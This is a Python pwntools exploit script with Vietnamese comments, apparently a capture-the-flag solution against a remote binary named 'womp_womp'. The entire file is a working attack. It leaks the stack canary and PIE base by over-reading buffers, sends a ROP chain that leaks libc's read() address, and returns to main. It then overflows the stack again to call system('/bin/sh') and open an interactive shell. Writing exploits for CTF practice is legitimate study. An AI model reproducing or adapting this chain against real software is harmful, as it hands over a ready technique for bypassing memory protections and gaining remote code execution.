from pwn import *
import os

# Khởi tạo Binary và Thư viện
exe = ELF('./womp_womp', checksec=False)
libc = ELF('./libcoreio.so', checksec=False) 
context.binary = exe
context.log_level = 'info'

# Tùy chọn chạy Local hoặc Remote
# io = process('./womp_womp')
io = remote('chall.ehax.in', 1337)

# ==========================================
# GIAI ĐOẠN 1: LEAK CANARY & PIE BASE
# ==========================================
io.recvuntil(b"Input log entry: ")
io.send(b"A" * 64)

io.recvuntil(b"[LOG] Entry received: ")
leak_1 = io.recv(88)
canary = u64(leak_1[72:80])
log.success(f"Stack Canary leaked: {hex(canary)}")

io.recvuntil(b"Input processing note: ")
io.send(b"B" * 32)

io.recvuntil(b"[PROC] Processing: ")
leak_2 = io.recv(48)
finalize_note_leak = u64(leak_2[32:40])
exe.address = finalize_note_leak - exe.symbols['finalize_note']
log.success(f"PIE Base calculated: {hex(exe.address)}")

# ==========================================
# GIAI ĐOẠN 2: LEAK ĐỊA CHỈ LIBC & RET2MAIN
# ==========================================
rop = ROP(exe)
rop(rdi=1, rsi=exe.got['read'])
rop.call(exe.symbols['write'])
rop.call(exe.symbols['main']) # Quay lại main() để đánh lần 2

payload = b"C" * 64
payload += p64(canary)
payload += p64(0)
payload += rop.chain()

io.recvuntil(b"Send final payload: ")
io.sendline(payload)

io.recvuntil(b"[VULN] Done.\n")
read_leak = u64(io.recv(6).ljust(8, b'\x00'))
log.success(f"Real Libc read() leaked at: {hex(read_leak)}")

# ==========================================
# GIAI ĐOẠN 3: RET2LIBC DÙNG SYSTEM (BỎ LỆNH RET ĐỆM)
# ==========================================
libc_real = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False) 

# Tính toán Libc Base
libc_real.address = read_leak - libc_real.symbols['read']
log.success(f"[+] Libc Base calculated: {hex(libc_real.address)}")

io.recvuntil(b"=== Womp Womp v1.0 ===\n")

# Đi qua hàm submit_note()
io.recvuntil(b"Input log entry: ")
io.send(b"A" * 64)       

# Đi qua hàm review_note()
io.recvuntil(b"Input processing note: ")
io.send(b"B" * 32)       

# Khởi tạo ROP chain từ thư viện Libc thật
rop2 = ROP(libc_real)

# Lấy địa chỉ chuỗi "/bin/sh"
binsh = next(libc_real.search(b'/bin/sh\x00'))

# CHÚ Ý: BỎ COMMENT HOẶC XOÁ LỆNH TÌM GADGET 'RET' Ở ĐÂY
# Gắn thẳng hàm system với tham số /bin/sh
rop2.system(binsh)

# Xây payload đập vỡ Stack lần 2
payload2 = b"C" * 64
payload2 += p64(canary)
payload2 += p64(0)
payload2 += rop2.chain()

io.recvuntil(b"Send final payload: ")
io.sendline(payload2)  # Vẫn giữ sendline() ở đây nhé

log.success("[+] Đã gửi Payload Ret2Libc! Enjoy your shell:")
io.interactive()